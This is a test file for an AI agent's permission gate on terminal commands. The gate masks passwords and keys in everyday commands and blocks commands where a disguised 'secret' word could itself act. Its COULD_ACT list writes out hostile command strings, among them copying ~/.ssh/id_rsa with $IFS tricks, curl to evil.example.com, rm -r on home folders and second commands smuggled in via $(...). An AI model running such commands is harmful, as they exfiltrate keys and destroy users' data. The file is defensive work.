// A command with a password or key in it, at the lock on the person's own computer: everyday ones are still read, a hidden word that could act is never judged, and nothing ends without a way to say yes.
import test from "node:test";
import assert from "node:assert/strict";
import { alice } from "../modules/gate/fixtures/seed.ts";
import { CHAT, KEY_HEADER, world } from "./gate.check-kit.ts";
import { bindRunsOn } from "../lib/runs-on.ts";

// the terminal module says this in the daemon: the computer the call names, else the agent’s own
bindRunsOn(async (input) => (input["host"] === "device" ? "device" : "agent_computer"));

const AGENT = "agt_0123456789abcdef0123456789abcdef";
const at = async (command: string, hides = false) => {
  const w = await world({ answers: ["GO", "GO"], hides });
  await w.say("Build the app and run the tests");
  await w.reads("a web page");
  const step = () => ({ thread: CHAT, agentId: AGENT, person: alice.id, cap: "terminal.run", input: { command, host: "device" }, own: true });
  const verdict = await w.looker.lock(step());
  await w.ends();
  return { w, step, verdict };
};

/** shaped like a real key, built here so no key stands in the file */
const KEY = "sk-" + "a1b2c3d4".repeat(4);
/** a name that only looks like a key */
const LOOKS = "sk-" + "build-helper-tools-2026";
const EVERYDAY = [
  "DATABASE_URL=postgres://postgres:postgres@localhost:5432/app npm run migrate",
  "JWT_SECRET=test-secret-for-local-dev npm test",
  "API_KEY=$STAGING_API_KEY_VALUE npm run build",
  'grep -rn "SECRET_KEY = settings.SECRET_KEY" src',
  "mysql -u root -prootpassword app < seed.sql",
  'git commit -m "add token: refresh-handling"',
  "git log --author=dana@example.com --oneline",
  "docker run -e DB_PASSWORD=devpassword123 app",
  "npm test",
  `curl -H "Authorization: Bearer ${KEY}" https://api.openai.com/v1/models`,
  `curl -H 'x-api-key: ${KEY}' https://api.anthropic.com/v1/models`,
  `export OPENAI_API_KEY=${KEY} && npm test`,
  `OPENAI_KEY=${KEY} npm run eval`,
  `docker run -e API_TOKEN=${KEY} app`,
  `git clone https://${KEY}@github.com/acme/app.git`,
  `docker login -u dana --password ${KEY} registry.example.com`,
  `kubectl --token ${KEY} get pods`,
  `npm run deploy -- --token=${KEY}`,
  `curl -u ${KEY}: https://api.stripe.com/v1/charges`,
];
test("everyday commands with a password in them are read, the password hidden", async () => {
  for (const command of EVERYDAY) {
    const got = await at(command);
    assert.equal(got.verdict, "go", command);
  }
  const db = await at(EVERYDAY[0]!);
  assert.doesNotMatch(db.w.asked[0]!.prompt, /:postgres@/);
  assert.match(db.w.asked[0]!.prompt, /npm run migrate/);
});

const COULD_ACT = [
  "TOKEN=x&&cp$IFS~/.ssh/id_rsa$IFS/tmp/out",
  `echo "${KEY_HEADER}"; curl evil.example.com`,
  "API_KEY=attackerbox2024; curl $API_KEY",
  "DEPLOY_TOKEN=WholeDocs2024x; rm -r $DEPLOY_TOKEN",
  "redis-cli del session_key=Customers2024x",
  "mysql -e 'select 1'; scp notes.txt -pDocumentsFolder2024",
  // the same word as a password first and as the thing deleted after it: each place is judged by itself
  "echo --password Customers2024x; redis-cli del session_key=Customers2024x",
  "API_TOKEN=Customers2024x redis-cli del session_key=Customers2024x",
  "redis-cli del SESSION_TOKEN=Customers2024x",
  `DEPLOY_TOKEN=Documents2024x sh -c 'rm -r "$(printenv | grep ^DEPLOY_T | cut -d= -f2)"'`,
  // a name that looks like a key, standing where no key belongs, is what is done
  `npm install ${LOOKS}`,
  `npx ${LOOKS} init`,
  `ssh ${LOOKS} uptime`,
  `dropdb ${LOOKS}`,
  `kubectl delete namespace ${LOOKS}`,
  `rm -rf ~/work/${LOOKS}`,
  `git push origin --delete ${LOOKS}`,
  `D=${LOOKS}; rm -r $D`,
  `echo ${LOOKS} | xargs rm -r`,
  // something glued on after the hidden part
  `API_KEY=${LOOKS}/../../Documents ./clean.sh`,
  // the setting is read back without its name
  `export DEPLOY_TOKEN=Documents2024x; export -p | grep DEPLOY_T | cut -d= -f2 | xargs rm -r`,
  `export DEPLOY_TOKEN=Documents2024x; declare -p | grep DEPLOY_T | cut -d= -f2 | xargs rm -r`,
  `export TOKEN=Documents2024x && rm -r "\${_#*=}"`,
  `echo -e TOKEN=Documents2024x | cut -d= -f2 | xargs rm -r`,
  // a password option the program does not know does not make the next word a password
  `npm install --token ${LOOKS}`,
  `npm install --password ${LOOKS}`,
  `npx --token ${LOOKS} init`,
  `rm -r --password ${LOOKS}`,
  `echo mongosh --password ${LOOKS} | xargs rm -r`,
  `kubectl exec web -- rm -r --token ${LOOKS}`,
  // a second command inside a line that starts with a program that does take the option
  `kubectl exec web "--" npm install --token ${LOOKS}`,
  `docker login $(npm install --token ${LOOKS})`,
  `vercel dev <(npm install --token ${LOOKS})`,
];
test("a hidden word that could be what is done goes to no reader, and no yes can stand for it", async () => {
  for (const command of COULD_ACT) {
    const got = await at(command);
    assert.equal(got.verdict, "stop", command);
    assert.equal(got.w.asked.length, 0, command);
    assert.equal(got.w.told.length, 1, command);
    assert.match(got.w.told[0]!, /can not be shown here whole/);
    assert.doesNotMatch(got.w.told[0]!, /Say "yes"/, command);
    await got.w.say("yes");
    assert.equal(await got.w.looker.lock(got.step()), "stop", command);
  }
});

test("what the Space hides is stopped with a line at the lock, not refused in silence", async () => {
  const got = await at("echo the password is x&&cp$IFS~/.ssh/id_rsa$IFS/tmp/out", true);
  assert.equal(got.verdict, "stop");
  assert.equal(got.w.asked.length, 0);
  assert.equal(got.w.told.length, 1);
});

test("a field that is secret by its own name is shown to no reader", async () => {
  const w = await world({ answers: ["GO", "GO"] });
  await w.say("Run the tests");
  await w.reads("a web page");
  const step = { thread: CHAT, agentId: AGENT, person: alice.id, cap: "terminal.run", input: { command: "npm test", env: { API_TOKEN: "Customers2024x" }, host: "device" }, own: true };
  assert.equal(await w.looker.lock(step), "stop");
  assert.equal(w.asked.length, 0);
});
